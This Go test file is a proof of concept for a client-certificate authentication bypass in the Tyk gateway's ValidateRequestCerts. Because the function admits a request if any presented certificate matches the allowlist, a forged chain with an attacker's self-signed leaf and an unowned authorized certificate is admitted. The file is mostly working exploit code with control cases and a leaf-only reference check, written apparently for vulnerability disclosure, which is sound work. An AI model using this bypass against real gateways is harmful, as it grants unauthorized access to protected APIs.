package crypto

// PoC: static-mTLS client-auth bypass in ValidateRequestCerts.
//
// ValidateRequestCerts loops over ALL r.TLS.PeerCertificates and admits the
// request if ANY presented certificate matches the allowlist. Under a TLS
// server whose ClientAuth == tls.RequestClientCert, only PeerCertificates[0]
// (the leaf) is cryptographically proven by the handshake (CertificateVerify).
// An attacker can therefore present a wire chain of
//
//	[ self-signed leaf A (attacker owns A's key) , authorized cert T (attacker does NOT own T's key) ]
//
// and be admitted because T matches the allowlist at index 1.
//
// This file only uses the real github.com/TykTechnologies/tyk/internal/crypto
// package plus crypto/tls; it does NOT boot the gateway.

import (
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"errors"
	"net/http"
	"net/http/httptest"
	"strconv"
	"testing"
	"time"
)

// buildAllowlistEntry reproduces certs.ParsePEMCertificate faithfully:
//   - certID = HexSHA256(DER)                         (certs/manager.go:343)
//   - Leaf.Extensions[0].Value = []byte(certID)       (certs/manager.go:376-378)
//
// i.e. it produces exactly the *tls.Certificate the gateway's CertificateManager
// hands to ValidateRequestCerts for a pinned client certificate.
func buildAllowlistEntry(t *testing.T, der []byte) *tls.Certificate {
	t.Helper()
	leaf, err := x509.ParseCertificate(der)
	if err != nil {
		t.Fatalf("parse allowlist cert: %v", err)
	}
	certID := HexSHA256(der) // same hash the manager caches
	leaf.Extensions = append([]pkix.Extension{{Value: []byte(certID)}}, leaf.Extensions...)
	return &tls.Certificate{
		Certificate: [][]byte{der},
		Leaf:        leaf,
	}
}

// validateLeafOnly is a "fixed" reference: it checks ONLY PeerCertificates[0]
// (the handshake-proven leaf) against the allowlist, using the exact same
// matching branches as ValidateRequestCerts. Used to isolate that the
// multi-cert loop is what admits the attacker.
func validateLeafOnly(r *http.Request, certs []*tls.Certificate) error {
	if r.TLS == nil || len(r.TLS.PeerCertificates) == 0 {
		return errors.New("no peer certs")
	}
	leaf := r.TLS.PeerCertificates[0]
	certID := HexSHA256(leaf.Raw)
	for _, c := range certs {
		if c == nil {
			continue
		}
		if c.Leaf.IsCA && verifyCertAgainstCA(c, leaf) == nil {
			return nil
		}
		if string(c.Leaf.Extensions[0].Value) == certID {
			return nil
		}
	}
	return errors.New("leaf not allowed")
}

func TestStaticMTLSChainBypass_PoC(t *testing.T) {
	// --- (a) authorized cert T (pinned on the allowlist) -----------------
	_, _, _, tTLS := GenCertificate(&x509.Certificate{
		Subject:  pkix.Name{CommonName: "authorized-client-T"},
		NotAfter: time.Now().Add(24 * time.Hour),
	}, true)
	tDER := tTLS.Certificate[0]
	allowT := buildAllowlistEntry(t, tDER) // the ONLY entry in the allowlist
	allowlist := []*tls.Certificate{allowT}
	fingerprintT := string(allowT.Leaf.Extensions[0].Value)

	// --- attacker leaf A (self-signed, attacker owns the private key) -----
	_, _, _, aTLS := GenCertificate(&x509.Certificate{
		Subject:  pkix.Name{CommonName: "attacker-leaf-A"},
		NotAfter: time.Now().Add(24 * time.Hour),
	}, true)
	aDER := aTLS.Certificate[0]

	// attacker's forged wire chain: [A, T]. A (index 0) is proven by the
	// handshake and the attacker owns its key; T (index 1) is simply attached.
	attackChain := tls.Certificate{
		Certificate: [][]byte{aDER, tDER},
		PrivateKey:  aTLS.PrivateKey, // A's key -> CertificateVerify succeeds for A only
	}
	// control chain: attacker presents only [A].
	onlyA := tls.Certificate{
		Certificate: [][]byte{aDER},
		PrivateKey:  aTLS.PrivateKey,
	}

	// --- (b) TLS server with ClientAuth = tls.RequestClientCert -----------
	handler := func(w http.ResponseWriter, r *http.Request) {
		err := ValidateRequestCerts(r, allowlist)
		leafErr := validateLeafOnly(r, allowlist)

		// Report everything via response headers (synchronized with client).
		w.Header().Set("X-Peer-Count", strconv.Itoa(len(r.TLS.PeerCertificates)))
		if len(r.TLS.PeerCertificates) > 0 {
			leafID := HexSHA256(r.TLS.PeerCertificates[0].Raw)
			w.Header().Set("X-Leaf-Matches-Allowlist", strconv.FormatBool(leafID == fingerprintT))
		}
		if len(r.TLS.PeerCertificates) > 1 {
			attachedID := HexSHA256(r.TLS.PeerCertificates[1].Raw)
			w.Header().Set("X-Attached-Matches-Allowlist", strconv.FormatBool(attachedID == fingerprintT))
		}
		w.Header().Set("X-LeafOnly-Rejects", strconv.FormatBool(leafErr != nil))

		if err != nil {
			w.Header().Set("X-Validate-Err", err.Error())
			w.WriteHeader(http.StatusForbidden) // mirrors CertificateCheckMW's 403
			return
		}
		w.WriteHeader(http.StatusOK) // ADMITTED
	}

	server := httptest.NewUnstartedServer(http.HandlerFunc(handler))
	server.TLS = &tls.Config{ClientAuth: tls.RequestClientCert} // the vulnerable setting
	server.StartTLS()
	defer server.Close()

	rootCAs := x509.NewCertPool()
	rootCAs.AddCert(server.Certificate())

	do := func(clientCert tls.Certificate) *http.Response {
		tr := &http.Transport{
			TLSClientConfig: &tls.Config{
				RootCAs:      rootCAs,
				Certificates: []tls.Certificate{clientCert},
			},
		}
		defer tr.CloseIdleConnections()
		resp, err := (&http.Client{Transport: tr}).Get(server.URL)
		if err != nil {
			t.Fatalf("request failed at TLS/HTTP layer: %v", err)
		}
		return resp
	}

	doExpectErr := func(clientCert tls.Certificate) error {
		tr := &http.Transport{
			TLSClientConfig: &tls.Config{
				RootCAs:      rootCAs,
				Certificates: []tls.Certificate{clientCert},
			},
		}
		defer tr.CloseIdleConnections()
		_, err := (&http.Client{Transport: tr}).Get(server.URL)
		return err
	}

	// === ATTACK: present [A, T], allowlist=[T] ===========================
	t.Run("attack_chain_[A,T]_is_ADMITTED", func(t *testing.T) {
		resp := do(attackChain)
		defer resp.Body.Close()

		t.Logf("peer certs sent to handler          : %s", resp.Header.Get("X-Peer-Count"))
		t.Logf("leaf(idx0=A) matches allowlist      : %s", resp.Header.Get("X-Leaf-Matches-Allowlist"))
		t.Logf("attached(idx1=T) matches allowlist  : %s", resp.Header.Get("X-Attached-Matches-Allowlist"))
		t.Logf("a leaf-only check would REJECT       : %s", resp.Header.Get("X-LeafOnly-Rejects"))
		t.Logf("ValidateRequestCerts status          : %d (200=ADMITTED,403=REJECTED)", resp.StatusCode)

		if resp.StatusCode != http.StatusOK {
			t.Fatalf("expected BYPASS (200), got %d err=%q", resp.StatusCode, resp.Header.Get("X-Validate-Err"))
		}
		if got := resp.Header.Get("X-Peer-Count"); got != "2" {
			t.Fatalf("expected 2 peer certs on the wire, got %s", got)
		}
		if resp.Header.Get("X-Leaf-Matches-Allowlist") != "false" {
			t.Fatalf("precondition broken: the proven leaf A must NOT match the allowlist")
		}
		if resp.Header.Get("X-Attached-Matches-Allowlist") != "true" {
			t.Fatalf("precondition broken: the attached cert T must match the allowlist")
		}
		if resp.Header.Get("X-LeafOnly-Rejects") != "true" {
			t.Fatalf("precondition broken: a leaf-only check must reject this request")
		}
		t.Log(">>> BYPASS CONFIRMED: attacker owning only A's key was admitted because unproven T sits at index 1.")
	})

	// === CONTROL: present only [A] -> must be REJECTED ===================
	t.Run("control_chain_[A]_is_REJECTED", func(t *testing.T) {
		resp := do(onlyA)
		defer resp.Body.Close()
		t.Logf("ValidateRequestCerts status          : %d (expect 403)", resp.StatusCode)
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("expected control [A] to be REJECTED (403), got %d", resp.StatusCode)
		}
		t.Log(">>> CONTROL OK: without T attached, the same attacker leaf A is denied.")
	})

	// === CONTROL: the "honest" way to claim T (T at index 0, no T key) ====
	// The attacker owns A's key, not T's. Putting T at index 0 forces the TLS
	// CertificateVerify to be checked against T's public key, which the
	// attacker cannot satisfy -> the handshake itself fails. This proves the
	// ONLY thing that makes [A,T] work is ValidateRequestCerts trusting an
	// unproven cert at index >= 1.
	t.Run("control_chain_[T]_with_A_key_FAILS_TLS_HANDSHAKE", func(t *testing.T) {
		spoofT := tls.Certificate{
			Certificate: [][]byte{tDER},        // present T as the leaf
			PrivateKey:  aTLS.PrivateKey,        // but sign with A's key (attacker has no T key)
		}
		err := doExpectErr(spoofT)
		t.Logf("handshake error presenting T-at-idx0 without T's key: %v", err)
		if err == nil {
			t.Fatalf("expected TLS handshake to FAIL when claiming T at index 0 without T's key")
		}
		t.Log(">>> CONTROL OK: attacker cannot authenticate AS T directly; TLS proves only index 0.")
	})
}
